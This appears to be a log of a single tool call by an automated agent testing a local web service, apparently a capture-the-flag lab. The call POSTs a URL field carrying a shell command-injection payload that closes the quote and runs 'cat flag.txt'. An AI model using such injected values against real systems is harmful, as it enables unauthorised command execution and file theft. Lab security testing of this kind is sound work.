# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"提交含命令注入 payload 的 URL，测试服务端是否经 shell 执行","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://example.com\"; cat flag.txt #"},"method":"POST","save-packet":true,"url":"http://127.0.0.1:5003/add_url"},"identifier":"inject_command_injection"}
```

